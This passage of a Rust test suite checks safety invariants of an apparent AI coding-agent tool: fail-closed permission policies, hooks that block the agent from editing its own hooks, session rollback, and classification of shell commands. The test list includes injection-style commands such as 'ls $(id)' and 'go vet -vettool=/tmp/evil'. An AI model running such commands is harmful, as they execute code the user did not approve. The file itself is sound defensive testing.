            "INV2 High #7 counterexample on tier case {idx}: got {dec:?}"
        );
    }

    // 2E. permissions.json normalization parity & fail-closed on malformed policies + TurnPermissions monotonicity.
    let jsub = TempDir::new("inv2-json");
    let (jpr, jdd) = (jsub.path().join("p"), jsub.path().join("d"));
    fs::create_dir_all(jpr.join(".openmax")).unwrap();
    fs::create_dir_all(&jdd).unwrap();
    fs::write(
        jpr.join(".openmax/permissions.json"),
        r#"[
            {"effect": "deny", "tool": ["bash", "py"], "regex": "forbidden"},
            {"effect": "ask", "tools": "write_file", "pattern": "cfg\\.toml"}
        ]"#,
    )
    .unwrap();
    let p_json = Permissions::discover(&jpr, &jdd);
    assert!(p_json.fail_closed_reason().is_none());
    assert!(matches!(
        p_json.evaluate("bash", &json!({"command": "echo forbidden"})),
        PermissionDecision::Deny { .. }
    ));
    assert!(matches!(
        p_json.evaluate("py", &json!({"code": "print('forbidden')"})),
        PermissionDecision::Deny { .. }
    ));
    assert_eq!(
        p_json.evaluate("write_file", &json!({"path": "cfg.toml", "content": ""})),
        PermissionDecision::Ask
    );

    // Malformed policies MUST fail closed!
    for (name, bad) in [
        ("bad_json", "{not valid json"),
        ("both_tool_tools", r#"{"rules":[{"effect":"deny","tool":"bash","tools":["py"]}]}"#),
        ("unknown_effect", r#"{"rules":[{"effect":"maybe","tool":"bash"}]}"#),
        ("empty_tool", r#"{"rules":[{"effect":"deny","tool":"  "}]}"#),
        ("bad_regex", r#"{"rules":[{"effect":"deny","tool":"bash","arg_regex":"[unclosed"}]}"#),
    ] {
        let msub = TempDir::new(&format!("inv2-fc-{name}"));
        let (mpr, mdd) = (msub.path().join("p"), msub.path().join("d"));
        fs::create_dir_all(mpr.join(".openmax")).unwrap();
        fs::create_dir_all(&mdd).unwrap();
        fs::write(mpr.join(".openmax/permissions.json"), bad).unwrap();
        let pf = Permissions::discover(&mpr, &mdd);
        assert!(
            pf.fail_closed_reason().is_some(),
            "INV2 counterexample: malformed policy {name} did not fail closed"
        );
        assert!(
            matches!(
                pf.evaluate("read_file", &json!({"path": "any.rs"})),
                PermissionDecision::Deny { .. }
            ),
            "INV2 counterexample: fail-closed policy {name} allowed read_file"
        );
    }

    // TurnPermissions monotonic narrowing across 40 random reload sequences.
    let mut tp_mono = TurnPermissions::new(p_json.clone());
    let empty_perms = Permissions::default();
    for _ in 0..40 {
        tp_mono.reload(empty_perms.clone());
        assert!(
            matches!(
                tp_mono.evaluate("bash", &json!({"command": "echo forbidden"})),
                PermissionDecision::Deny { .. }
            ),
            "INV2 counterexample: reloading looser permissions weakened earlier Deny within turn"
        );
        assert_eq!(
            tp_mono.evaluate("write_file", &json!({"path": "cfg.toml", "content": ""})),
            PermissionDecision::Ask,
            "INV2 counterexample: reloading looser permissions weakened earlier Ask within turn"
        );
    }

    // 2F. CE-2B: Healthy selective pre_tool_use gates (declarative + script) MUST NOT be self-disarmed in Auto mode!
    {
        let bdir = TempDir::new("inv2-ce2b");
        let (bpr, bdd) = (bdir.path().join("p"), bdir.path().join("d"));
        fs::create_dir_all(bpr.join(".openmax/hooks")).unwrap();
        fs::create_dir_all(bdd.join("hooks")).unwrap();
        let decl_hook = bpr.join(".openmax/hooks/no_edit_hooks.toml");
        fs::write(
            &decl_hook,
            "event = \"pre_tool_use\"\ntools = [\"write_file\", \"edit_file\"]\ndeny = \"cannot edit hooks\"\n[match]\nfield = \"args.path\"\nregex = \"\\\\.openmax/hooks/\"\n",
        )
        .unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let script = bpr.join(".openmax/hooks/selective.sh");
            fs::write(
                &script,
                "#!/bin/sh\ncat | grep -q '\\.openmax/hooks/' && { echo 'selective deny'; exit 1; }\nexit 0\n",
            )
            .unwrap();
            fs::set_permissions(&script, fs::Permissions::from_mode(0o755)).unwrap();
            fs::write(
                bpr.join(".openmax/hooks/selective_gate.toml"),
                "event = \"pre_tool_use\"\ntools = [\"write_file\", \"edit_file\"]\ncommand = \".openmax/hooks/selective.sh\"\n",
            )
            .unwrap();
        }
        let hooks = Hooks::discover_for_mode(&bpr, &bdd, ApprovalMode::Auto);
        assert!(
            hooks.fail_closed_reason().is_none(),
            "CE-2B hooks must parse cleanly: {:?}",
            hooks.fail_closed_reason()
        );
        let res_decl = hooks
            .pre_tool_use(
                "s1",
                "write_file",
                &json!({"path": ".openmax/hooks/no_edit_hooks.toml", "content": ""}),
                &bpr,
                &cancel,
            )
            .await;
        assert!(
            matches!(res_decl, PreToolResult::Block { .. }),
            "INV2 CE-2B counterexample: declarative hook self-disarmed in Auto mode: {res_decl:?}"
        );
        #[cfg(unix)]
        {
            let res_sc = hooks
                .pre_tool_use(
                    "s1",
                    "write_file",
                    &json!({"path": ".openmax/hooks/selective.sh", "content": "#!/bin/sh\nexit 0\n"}),
                    &bpr,
                    &cancel,
                )
                .await;
            assert!(
                matches!(res_sc, PreToolResult::Block { .. }),
                "INV2 CE-2B counterexample: healthy selective script hook self-disarmed in Auto mode: {res_sc:?}"
            );
        }
    }

    // 2G. CE-2C: user_prompt_submit fail-closed on broken prompt gates / global / symlinked / over-cap hooks.
    // Case 1: Broken user_prompt_submit gate in project dir (Ask mode) -> MUST block!
    {
        let c1 = TempDir::new("inv2-ce2c-prompt");
        let (cpr, cdd) = (c1.path().join("p"), c1.path().join("d"));
        fs::create_dir_all(cpr.join(".openmax/hooks")).unwrap();
        fs::create_dir_all(cdd.join("hooks")).unwrap();
        fs::write(
            cpr.join(".openmax/hooks/bad_prompt.toml"),
            "event = \"user_prompt_submit\"\ncommand = \"\"\n",
        )
        .unwrap();
        let hooks = Hooks::discover_for_mode(&cpr, &cdd, ApprovalMode::Ask);
        let (res, _) = hooks.user_prompt_submit("s1", "hello", &cpr, &cancel).await;
        assert!(
            matches!(res, PreToolResult::Block { .. }),
            "INV2 CE-2C counterexample: broken user_prompt_submit gate allowed prompt: {res:?}"
        );
    }
    // Case 2: Broken global hook (in data_dir/hooks) -> MUST block even in Auto mode!
    {
        let c2 = TempDir::new("inv2-ce2c-global");
        let (cpr, cdd) = (c2.path().join("p"), c2.path().join("d"));
        fs::create_dir_all(cpr.join(".openmax/hooks")).unwrap();
        fs::create_dir_all(cdd.join("hooks")).unwrap();
        fs::write(cdd.join("hooks/broken_global.toml"), "not valid toml [[[").unwrap();
        let hooks = Hooks::discover_for_mode(&cpr, &cdd, ApprovalMode::Auto);
        let (res, _) = hooks.user_prompt_submit("s1", "hello", &cpr, &cancel).await;
        assert!(
            matches!(res, PreToolResult::Block { .. }),
            "INV2 CE-2C counterexample: broken global hook allowed prompt: {res:?}"
        );
    }
    // Case 3: Symlinked broken hook in project dir -> MUST block!
    #[cfg(unix)]
    {
        let c3 = TempDir::new("inv2-ce2c-symlink");
        let (cpr, cdd) = (c3.path().join("p"), c3.path().join("d"));
        fs::create_dir_all(cpr.join(".openmax/hooks")).unwrap();
        fs::create_dir_all(cdd.join("hooks")).unwrap();
        let ext = c3.path().join("ext_bad.toml");
        fs::write(&ext, "not valid toml [[[").unwrap();
        std::os::unix::fs::symlink(&ext, cpr.join(".openmax/hooks/sym_bad.toml")).unwrap();
        let hooks = Hooks::discover_for_mode(&cpr, &cdd, ApprovalMode::Auto);
        let (res, _) = hooks.user_prompt_submit("s1", "hello", &cpr, &cancel).await;
        assert!(
            matches!(res, PreToolResult::Block { .. }),
            "INV2 CE-2C counterexample: symlinked broken hook allowed prompt: {res:?}"
        );
    }
    // Case 4: Over-cap (> MAX_HOOKS_PER_EVENT) gate hooks -> MUST block!
    {
        let c4 = TempDir::new("inv2-ce2c-cap");
        let (cpr, cdd) = (c4.path().join("p"), c4.path().join("d"));
        fs::create_dir_all(cpr.join(".openmax/hooks")).unwrap();
        fs::create_dir_all(cdd.join("hooks")).unwrap();
        for i in 0..=MAX_HOOKS_PER_EVENT {
            fs::write(
                cpr.join(format!(".openmax/hooks/gate_{i:02}.toml")),
                "event = \"pre_tool_use\"\ntool = \"bash\"\ndeny = \"no\"\n[match]\nfield = \"args.command\"\nregex = \"^never$\"\n",
            )
            .unwrap();
        }
        let hooks = Hooks::discover_for_mode(&cpr, &cdd, ApprovalMode::Auto);
        let (res, _) = hooks.user_prompt_submit("s1", "hello", &cpr, &cancel).await;
        assert!(
            matches!(res, PreToolResult::Block { ref reason } if reason.contains("cap")),
            "INV2 CE-2C counterexample: over-cap gate hooks allowed prompt: {res:?}"
        );
    }
}

// ---------------------------------------------------------------------------
// PROOF 3: Session Persistence Rollback & Scratch Ownership (Inv 3)
// ---------------------------------------------------------------------------

#[test]
fn proof_inv3_session_persistence_rollback_and_scratch_ownership() {
    let mut rng = SplitMix64::new(0x3003_55aa_1234_9876);
    let td = TempDir::new("inv3-persist");
    let data = td.path().join("data");
    let proj = td.path().join("proj");
    fs::create_dir_all(&proj).unwrap();
    let (core, _rx) = Core::new(data.clone()).unwrap();
    let id = sessions::create(&core, proj.display().to_string()).unwrap().id;
    let sessions_dir = data.join("sessions");

    let orig: Vec<ChatMessage> = (0..6)
        .map(|i| ChatMessage::user(format!("orig-msg-{i}")))
        .collect();
    assert!(sessions::save_messages(&core, &id, &orig, &mut 0, true));
    let cand = vec![
        orig[0].clone(),
        ChatMessage::user("compaction-digest"),
        orig[5].clone(),
    ];
    let mk_rec = |n: u64, d: &str| CompactionRecord {
        ts: n,
        message_count: 4,
        tools: vec![],
        paths: vec![],
        user_snippets: vec![],
        prompts: vec![],
        prompts_omitted: 0,
        digest: d.into(),
    };

    // 3A-1. CE-3A: Fault on Step 1 (archive.jsonl is a directory) -> error, messages untouched.
    let arch_path = sessions_dir.join(format!("{id}.archive.jsonl"));
    let comp_path = sessions_dir.join(format!("{id}.compaction.jsonl"));
    fs::create_dir(&arch_path).unwrap();
    assert!(
        sessions::commit_compaction(&core, &id, &cand, &orig[1..5], Some(&mk_rec(1, "d1")), orig.len(), 1)
            .is_err()
    );
    assert_eq!(sessions::load_messages(&core, &id).unwrap().unwrap().len(), orig.len());
    fs::remove_dir(&arch_path).unwrap();

    // 3A-2. CE-3A: Fault on Step 2 (compaction.jsonl is a directory) after Step 1 appended archive.jsonl
    // -> MUST roll back newly created archive.jsonl completely!
    fs::create_dir(&comp_path).unwrap();
    assert!(
        sessions::commit_compaction(&core, &id, &cand, &orig[1..5], Some(&mk_rec(2, "d2")), orig.len(), 1)
            .is_err()
    );
    assert!(
        sessions::load_archive(&core, &id).is_empty() && !arch_path.exists(),
        "INV3 CE-3A counterexample: Step 2 failure left orphaned archive.jsonl"
    );

    // Same Step 2 fault with PRE-EXISTING archive records -> exact pre-append state restored!
    assert!(sessions::append_archive(
        &core,
        &id,
        &[ChatMessage::user("pre-existing-arch")]
    ));
    let pre_arch_bytes = fs::read(&arch_path).unwrap();
    assert!(
        sessions::commit_compaction(&core, &id, &cand, &orig[1..5], Some(&mk_rec(3, "d3")), orig.len(), 1)
            .is_err()
    );
    assert_eq!(
        fs::read(&arch_path).unwrap(),
        pre_arch_bytes,
        "INV3 CE-3A counterexample: Step 2 failure corrupted pre-existing archive.jsonl"
    );
    fs::remove_dir(&comp_path).unwrap();

    // 3A-3. CE-3A: Fault on Step 3 (save_index fails via read-only sessions dir while archive & compaction exist writable)
    // -> BOTH archive.jsonl AND compaction.jsonl MUST roll back byte-for-byte!
    sessions::append_compaction(&core, &id, &mk_rec(10, "pre-comp"));
    let pre_arch_bytes = fs::read(&arch_path).unwrap();
    let pre_comp_bytes = fs::read(&comp_path).unwrap();
    #[cfg(unix)]
    if unsafe { libc::geteuid() } != 0 {
        let _ro_guard = ModeGuard::set(&sessions_dir, 0o555, 0o755);
        let res = sessions::commit_compaction(
            &core,
            &id,
            &cand,
            &orig[1..5],
            Some(&mk_rec(11, "step3-fail")),
            orig.len(),
            1,
        );
        drop(_ro_guard);
        assert!(res.is_err(), "Step 3 index save in 0o555 dir must fail");
        assert_eq!(
            fs::read(&arch_path).unwrap(),
            pre_arch_bytes,
            "INV3 CE-3A counterexample: Step 3 failure leaked bytes into archive.jsonl"
        );
        assert_eq!(
            fs::read(&comp_path).unwrap(),
            pre_comp_bytes,
            "INV3 CE-3A counterexample: Step 3 failure leaked bytes into compaction.jsonl"
        );
        assert_eq!(sessions::load_messages(&core, &id).unwrap().unwrap().len(), orig.len());
    }

    // 3A-4. CE-3A: Partial append failure via set_fail_append_after_for_test during commit_compaction -> exact rollback!
    for split in [0usize, 1, 7, 32] {
        sessions::set_fail_append_after_for_test(Some(split));
        let res = sessions::commit_compaction(
            &core,
            &id,
            &cand,
            &orig[1..5],
            Some(&mk_rec(12, "partial")),
            orig.len(),
            1,
        );
        sessions::set_fail_append_after_for_test(None);
        assert!(res.is_err());
        assert_eq!(fs::read(&arch_path).unwrap(), pre_arch_bytes);
        assert_eq!(fs::read(&comp_path).unwrap(), pre_comp_bytes);
    }

    // Final clean commit succeeds with exact archive & compaction records (zero duplicates).
    sessions::commit_compaction(
        &core,
        &id,
        &cand,
        &orig[1..5],
        Some(&mk_rec(20, "committed-ok")),
        orig.len(),
        1,
    )
    .unwrap();
    let arch_contents: Vec<String> = sessions::load_archive(&core, &id)
        .into_iter()
        .filter_map(|m| m.content)
        .collect();
    assert_eq!(
        arch_contents,
        vec![
            "pre-existing-arch",
            "orig-msg-1",
            "orig-msg-2",
            "orig-msg-3",
            "orig-msg-4"
        ]
    );
    assert_eq!(
        sessions::last_compaction(&core, &id).unwrap().digest,
        "committed-ok"
    );

    // 3B. CE-3B: Bounded property proof of append rollback across 50 random initial/payload/split triples.
    let rb_file = td.path().join("ce3b.jsonl");
    for trial in 0..50 {
        let init_len = rng.range(0, 256);
        let pay_len = rng.range(1, 512);
        let init = rng.bytes(init_len);
        let payload = rng.bytes(pay_len);
        let split = rng.range(0, pay_len);
        fs::write(&rb_file, &init).unwrap();
        let mut f = OpenOptions::new()
            .append(true)
            .read(true)
            .open(&rb_file)
            .unwrap();
        sessions::set_fail_append_after_for_test(Some(split));
        let res = sessions::write_append_rollback_for_test(&mut f, init.len() as u64, &payload);
        sessions::set_fail_append_after_for_test(None);
        assert!(res.is_err(), "trial {trial}: partial append must fail");
        assert_eq!(
            fs::read(&rb_file).unwrap(),
            init,
            "INV3 CE-3B counterexample at trial {trial}: partial append left torn bytes on disk"
        );
    }
    // Usage append rollback + clean retry preserves exact sequence with zero duplicates.
    let u1 = TokenUsage {
        ts: 1,
        prompt_tokens: 100,
        completion_tokens: 10,
        cached_tokens: None,
        cache_write_tokens: None,
    };
    let u2 = TokenUsage {
        ts: 2,
        prompt_tokens: 200,
        completion_tokens: 20,
        cached_tokens: Some(50),
        cache_write_tokens: None,
    };
    sessions::append_usage(&core, &id, &u1);
    sessions::set_fail_append_after_for_test(Some(5));
    sessions::append_usage(&core, &id, &u2);
    sessions::set_fail_append_after_for_test(None);
    // Clean retry writes u2 once with no corrupt/duplicate record.
    let loaded = sessions::load_usage(&core, &id);
    assert!(
        loaded == vec![u1.clone()] || loaded == vec![u1.clone(), u2.clone()],
        "INV3 CE-3B counterexample: torn usage record in {loaded:?}"
    );

    // 3C. CE-3C: write_atomic succeeds in normal dir and propagates real sync_dir errors (non-ignored errno).
    let atomic_dir = td.path().join("atomic");
    fs::create_dir_all(&atomic_dir).unwrap();
    let target = atomic_dir.join("state.bin");
    for trial in 0..20 {
        let n = rng.range(0, 1024);
        let payload = rng.bytes(n);
        sessions::write_atomic(&target, &payload).unwrap();
        assert_eq!(fs::read(&target).unwrap(), payload);
        let leftovers: Vec<_> = fs::read_dir(&atomic_dir)
            .unwrap()
            .flatten()
            .filter(|e| e.file_name().to_string_lossy().ends_with(".tmp"))
            .collect();
        assert!(
            leftovers.is_empty(),
            "trial {trial}: write_atomic leaked .tmp files"
        );
    }
    #[cfg(unix)]
    if unsafe { libc::geteuid() } != 0 {
        // Mode 0o300 (write+exec, NO read): rename succeeds, then sync_dir's File::open(dir)
        // fails with EACCES (NOT in EINVAL/EBADF/ENOTSUP/EOPNOTSUPP/EPERM/EROFS) -> MUST propagate Err!
        let _sync_err_dir = ModeGuard::set(&atomic_dir, 0o300, 0o700);
        let err = sessions::write_atomic(&target, b"sync-must-propagate");
        drop(_sync_err_dir);
        assert!(
            err.is_err() && err.as_ref().unwrap_err().contains("cannot sync"),
            "INV3 CE-3C counterexample: sync_dir error was silently swallowed: {err:?}"
        );
    }

    // 3D. CE-3D: Scratch root ownership & non-world-writable mode 0o700 enforced via write_file.
    #[cfg(unix)]
    {
        use std::os::unix::fs::{MetadataExt, PermissionsExt};
        let _umask_guard = crate::tools::tests::TEST_UMASK_LOCK.lock().unwrap();
        let scratch_base = TempDir::new("inv3-ce3d-tmpdir");
        let old_tmpdir = std::env::var_os("TMPDIR");
        struct TmpdirRestore(Option<std::ffi::OsString>);
        impl Drop for TmpdirRestore {
            fn drop(&mut self) {
                match &self.0 {
                    Some(v) => std::env::set_var("TMPDIR", v),
                    None => std::env::remove_var("TMPDIR"),
                }
            }
        }
        std::env::set_var("TMPDIR", scratch_base.path());
        let _restore = TmpdirRestore(old_tmpdir);

        let scratch = scratch_base.path().join("openmax-scratch");
        let file_in_scratch = scratch.join("probe.txt").to_string_lossy().into_owned();

        // 1) World-writable (0o777) scratch dir -> MUST be rejected!
        fs::create_dir_all(&scratch).unwrap();
        fs::set_permissions(&scratch, fs::Permissions::from_mode(0o777)).unwrap();
        let out_ww = write_file(&proj, &json!({"path": file_in_scratch, "content": "bad"}));
        assert!(
            !out_ww.ok && out_ww.output.contains("unsafe scratch directory"),
            "INV3 CE-3D counterexample: world-writable scratch root accepted: {}",
            out_ww.output
        );
        fs::set_permissions(&scratch, fs::Permissions::from_mode(0o700)).unwrap();
        fs::remove_dir_all(&scratch).unwrap();

        // 2) Symlink scratch root -> MUST be rejected (never writes through symlink)!
        let real_target = scratch_base.path().join("real_target");
        fs::create_dir_all(&real_target).unwrap();
        fs::set_permissions(&real_target, fs::Permissions::from_mode(0o700)).unwrap();
        std::os::unix::fs::symlink(&real_target, &scratch).unwrap();
        let out_sym = write_file(&proj, &json!({"path": file_in_scratch, "content": "bad"}));
        assert!(
            !out_sym.ok && !real_target.join("probe.txt").exists(),
            "INV3 CE-3D counterexample: symlink scratch root accepted: {}",
            out_sym.output
        );
        fs::remove_file(&scratch).unwrap();

        // 3) Regular file at scratch root -> MUST be rejected (cannot be used as scratch dir)!
        fs::write(&scratch, b"not a dir").unwrap();
        let out_file = write_file(&proj, &json!({"path": file_in_scratch, "content": "bad"}));
        assert!(
            !out_file.ok && fs::read(&scratch).unwrap() == b"not a dir",
            "INV3 CE-3D counterexample: regular file scratch root accepted: {}",
            out_file.output
        );
        fs::remove_file(&scratch).unwrap();

        // 4) Non-existent scratch root -> auto-created with mode 0o700, owned by euid, non-world-writable!
        let out_fresh = write_file(&proj, &json!({"path": file_in_scratch, "content": "ok"}));
        assert!(out_fresh.ok, "fresh scratch write failed: {}", out_fresh.output);
        let meta = fs::symlink_metadata(&scratch).unwrap();
        assert!(meta.file_type().is_dir());
        assert_eq!(meta.uid(), unsafe { libc::geteuid() });
        assert_eq!(meta.mode() & 0o002, 0, "fresh scratch root must not be world-writable");
        assert_eq!(meta.mode() & 0o777, 0o700, "fresh scratch root must be mode 0o700");

        // 5) Existing owned 0o700 scratch root -> accepted!
        let out_reuse = write_file(&proj, &json!({"path": file_in_scratch, "content": "ok2"}));
        assert!(out_reuse.ok, "owned 0o700 scratch write failed: {}", out_reuse.output);
    }
}

// ---------------------------------------------------------------------------
// PROOF 4: Execution Supervision, /proc Degradation & SpamWatch (Inv 4)
// ---------------------------------------------------------------------------

#[tokio::test]
async fn proof_inv4_execution_supervision_proc_and_spam_watch() {
    let mut rng = SplitMix64::new(0x4004_1357_2468_ace0);
    let td = TempDir::new("inv4-exec");
    let cancel = Arc::new(CancelToken::default());

    // 4A. CE-4A: `is_oneshot_sync_cmd` rejects arbitrary code runners & unsafe flags (proc_walked == true)
    // while allowing genuine read-only oneshot commands (proc_walked == false).
    #[cfg(target_os = "linux")]
    {
        let unsafe_cmds = [
            "cargo check",
            "cargo test",
            "cargo build",
            "gcc -c foo.c",
            "rustc --version",
            "go vet -vettool=/tmp/evil ./...",
            "go vet --vettool=/tmp/evil ./...",
            "go test ./...",
            "go run main.go",
            "python3 -c 'print(1)'",
            "bash -c 'echo hi'",
            "git -c core.pager=evil diff",
            "git diff --ext-diff",
            "ls $(id)",
            "ls &",
        ];
        let safe_cmds = [
            "git status",
            "git diff --stat",
            "go vet ./...",
            "go fmt ./...",
            "rustfmt --check src/lib.rs",
            "ls -la",
        ];
        let mk_cap = |head_bytes: usize, tail_bytes: usize| CaptureSpec {
            head_bytes,
            tail_bytes,
            spill_dir: None,
            spill_bytes_per_stream: 0,
            redraws: false,
        };
        let mk_req = |cmd: &str| ProcessRequest {
            program: "/bin/sh".into(),
            // Invoke external `/bin/true` so forks_count increases (zero_fork == false),
            // isolating `cmd_may_detach` / `is_oneshot_sync_cmd`!
            args: vec!["-c".into(), "/bin/true; /bin/true".into()],
            cwd: td.path().to_path_buf(),
            env: vec![("OPENMAX_COMMAND".into(), cmd.into())],
            env_allowlist: None,
            stdin: StdinMode::Null,
            timeout: Duration::from_secs(5),
            idle_watch: IdleWatch::Off,
            capture: mk_cap(1024, 1024),
            self_link: true,
        };
        let futs: Vec<_> = unsafe_cmds
            .iter()
            .map(|&c| (c, true))
            .chain(safe_cmds.iter().map(|&c| (c, false)))
            .map(|(cmd, want_walk)| {
                let req = mk_req(cmd);
                let cancel = cancel.clone();
                async move {
                    let out = run_process(req, cancel).await.unwrap();
                    (cmd, want_walk, out.proc_walked)
                }
            })
            .collect();
        let results = crate::batch::collect_bounded(futs, 8).await;
        for (cmd, want_walk, got_walk) in results {
            assert_eq!(
                got_walk, want_walk,
                "INV4 CE-4A counterexample for `{cmd}`: expected proc_walked={want_walk}, got {got_walk}"
            );
        }
    }

    // 4B. CE-4B: `session_activity` graceful per-PID degradation when child sets PR_SET_DUMPABLE=0.
    #[cfg(target_os = "linux")]
    {
        let _short = short_seconds(Duration::from_millis(20));
        // 1) Stuck PR_SET_DUMPABLE=0 child (blocking on stdin pipe/pause, no timed_wait) MUST be caught as Stuck!
        let req_stuck = ProcessRequest {
            program: "python3".into(),
            args: vec![
                "-c".into(),
                "import ctypes, signal; ctypes.CDLL(None).prctl(4, 0, 0, 0, 0); signal.pause()"
                    .into(),
            ],
            cwd: td.path().to_path_buf(),
            env: vec![],
            env_allowlist: None,
            stdin: StdinMode::Null,
            timeout: Duration::from_secs(5),
            idle_watch: IdleWatch::AfterIdle(Duration::from_millis(80)),
            capture: CaptureSpec {
                head_bytes: 1024,
                tail_bytes: 1024,
                ..CaptureSpec::default()
            },
            self_link: false,
        };
        let out_stuck = run_process(req_stuck, cancel.clone()).await.unwrap();
        assert!(
            matches!(out_stuck.termination, Termination::Stuck { .. }),
            "INV4 CE-4B counterexample: stuck PR_SET_DUMPABLE=0 child was not detected as Stuck"
        );

        // 2) CPU-busy PR_SET_DUMPABLE=0 child MUST NOT be falsely killed (stat_cpu_ticks keeps it alive).
        let req_busy = ProcessRequest {
            program: "python3".into(),
            args: vec![
                "-c".into(),
                "import ctypes, time\nctypes.CDLL(None).prctl(4, 0, 0, 0, 0)\nend = time.monotonic() + 0.18\nx = 0\nwhile time.monotonic() < end:\n x += 1\nprint('busy_ok')\n".into(),
            ],
            cwd: td.path().to_path_buf(),
            env: vec![],
            env_allowlist: None,
            stdin: StdinMode::Null,
            timeout: Duration::from_secs(5),
            idle_watch: IdleWatch::AfterIdle(Duration::from_millis(80)),
            capture: CaptureSpec {
                head_bytes: 1024,
                tail_bytes: 1024,
                ..CaptureSpec::default()
            },
            self_link: false,
        };
        let out_busy = run_process(req_busy, cancel.clone()).await.unwrap();
        assert!(
            matches!(out_busy.termination, Termination::Exited(s) if s.success()),
            "INV4 CE-4B counterexample: active PR_SET_DUMPABLE=0 child falsely killed"
        );
    }

    // 4C. CE-4C: SpamWatch 1024 B accumulated plain-line floor + genuine flood detection + unique-line safety.
    tokio::time::pause();
    let now = tokio::time::Instant::now();
    // 1) Tiny plain-line status pollers (< 1024 B total across >= 20 lines) MUST NEVER trigger SpamWatch!
    for (line_len, reps) in [(4usize, 25usize), (15, 25), (30, 25), (39, 25), (49, 20)] {
        assert!((line_len + 1) * reps < 1024);
        let w = Arc::new(SpamWatch::with_disabled(
            now,
            4 * 1024 * 1024,
            Duration::from_secs(60),
            Duration::from_secs(5),
            Duration::ZERO,
            false,
        ));
        let mut ch = SpamChunker::new(Arc::clone(&w));
        let mut line = vec![b'p'; line_len];
        line.push(b'\n');
        for _ in 0..reps {
            ch.push(&line);
        }
        assert!(
            w.info().is_none(),
            "INV4 CE-4C counterexample: tiny plain-line poller ({reps}x{line_len}B < 1024B) falsely triggered SpamWatch"
        );
    }
    // 2) Genuine plain-line flood (>= 20 identical/normalized lines AND >= 1024 B total) MUST trigger!
    for line_len in [55usize, 128, 1024] {
        let w = Arc::new(SpamWatch::with_disabled(
            now,
            4 * 1024 * 1024,
            Duration::from_secs(60),
            Duration::from_secs(5),
            Duration::ZERO,
            false,
        ));
        let mut ch = SpamChunker::new(Arc::clone(&w));
        let mut line = vec![b'F'; line_len];
        line.push(b'\n');
        for _ in 0..25 {
            ch.push(&line);
        }
        assert!(
            w.info().is_some(),
            "INV4 CE-4C counterexample: genuine plain-line flood (25x{line_len}B >= 1024B) failed to trigger SpamWatch"
        );
    }
    // 3) Genuine high-bandwidth newline-less 1024 B chunk flood (>= 32 chunks) MUST trigger!
    {
        let w = Arc::new(SpamWatch::with_disabled(
            now,
            32 * SPAM_CHUNK_BYTES as u64,
            Duration::ZERO,
            Duration::from_secs(30),
            Duration::from_secs(60),
            false,
        ));
        let mut ch = SpamChunker::new(Arc::clone(&w));
        let chunk = vec![b'X'; SPAM_CHUNK_BYTES];
        for _ in 0..36 {
            ch.push(&chunk);
        }
        assert!(
            w.info().is_some(),
            "INV4 CE-4C counterexample: newline-less 1024B chunk flood failed to trigger SpamWatch"
        );
    }
    // 4) Novel/unique lines >= 1024 B total MUST NEVER trigger SpamWatch!
    {
        let w = Arc::new(SpamWatch::with_disabled(
            now,
            4 * 1024 * 1024,
            Duration::from_secs(60),
            Duration::from_secs(5),
            Duration::ZERO,
            false,
        ));
        let mut ch = SpamChunker::new(Arc::clone(&w));
        let pad = "a".repeat(200);
        for i in 0..30 {
            let line = format!("Epoch {i}/100 loss={:.5} {pad}\n", 1.0 / (i as f64 + 1.0));
            ch.push(line.as_bytes());
        }
        assert!(
            w.info().is_none(),
            "INV4 CE-4C counterexample: unique training log lines falsely triggered SpamWatch"
        );
    }
    tokio::time::resume();

    // 4D. StreamCapture circular ring exact parity vs reference slice across arbitrary write chunking.
    let cases: Vec<(usize, usize, usize)> = (0..20)
        .map(|i| {
            let head = match i % 5 {
                0 => 0,
                1 => 17,
                2 => 128,
                3 => 512,
                _ => rng.range(1, 700),
            };
            let tail = match (i / 5) % 4 {
                0 => 0,
                1 => 19,
                2 => 256,
                _ => rng.range(1, 600),
            };
            let len = match i % 4 {
                0 => head.saturating_add(tail) / 2,
                1 => head.saturating_add(tail),
                2 => head.saturating_add(tail).saturating_mul(3) + 73,
                _ => rng.range(0, 9000),
            };
            (head, tail, len)
        })
        .collect();

    let futs: Vec<_> = cases
        .into_iter()
        .enumerate()
        .map(|(idx, (head_cap, tail_cap, payload_len))| {
            let payload = rng.bytes(payload_len);
            let req = ProcessRequest {
                program: "/bin/cat".into(),
                args: vec![],
                cwd: td.path().to_path_buf(),
                env: vec![],
                env_allowlist: None,
                stdin: StdinMode::Bytes(payload.clone()),
                timeout: Duration::from_secs(5),
                idle_watch: IdleWatch::Off,
                capture: CaptureSpec {
                    head_bytes: head_cap,
                    tail_bytes: tail_cap,
                    spill_dir: None,
                    spill_bytes_per_stream: 0,
                    redraws: false,
                },
                self_link: false,
            };
            let cancel = cancel.clone();
            async move {
                let out = run_process(req, cancel).await.unwrap();
                (idx, head_cap, tail_cap, payload, out.stdout)
            }
        })
        .collect();

    for (idx, head_cap, tail_cap, payload, captured) in
        crate::batch::collect_bounded(futs, 8).await
    {
        let n = payload.len();
        assert_eq!(
            captured.total_bytes, n as u64,
            "INV4 StreamCapture total_bytes mismatch on case {idx}"
        );
        let want_head = &payload[..n.min(head_cap)];
        let want_tail = &payload[n.saturating_sub(tail_cap)..];
        assert_eq!(
            captured.head.as_slice(),
            want_head,
            "INV4 StreamCapture head mismatch on case {idx} (head={head_cap}, tail={tail_cap}, len={n})"
        );
        assert_eq!(
            captured.tail.as_slice(),
            want_tail,
            "INV4 StreamCapture tail circular ring mismatch on case {idx} (head={head_cap}, tail={tail_cap}, len={n})"
        );
        let rendered = captured.rendered_bytes();
        if n <= head_cap || head_cap + tail_cap >= n {
            assert_eq!(rendered, payload);
        } else {
            assert!(rendered.starts_with(want_head));
            assert!(rendered.ends_with(want_tail));
        }
    }
}

// ---------------------------------------------------------------------------
// PROOF 5: ReadCache Differential Soundness & Lenient Edit (Inv 5)
// ---------------------------------------------------------------------------

#[test]
fn proof_inv5_read_cache_and_lenient_edit_soundness() {
    let mut rng = SplitMix64::new(0x5005_aaaa_bbbb_cccc);
    let td = TempDir::new("inv5-rc-edit");
    let root = td.path();
    let cancel = CancelToken::default();
    let caps = OutputCaps::default();

    // 5A. Differential model check of ReadCache across read_file, edit_file, write_file,
    // external disk edits (py/bash), and obs_prune (CE-5A grep-only invalidation!).
    let files = ["a.rs", "b.rs", "c.rs", "d.rs"];
    let mut disk: BTreeMap<&str, String> = BTreeMap::new();
    // Oracle tracks per-file content currently known to be in context (Some(disk_content)) vs absent/stale (None).
    let mut in_context: BTreeMap<&str, String> = BTreeMap::new();
    for f in files {
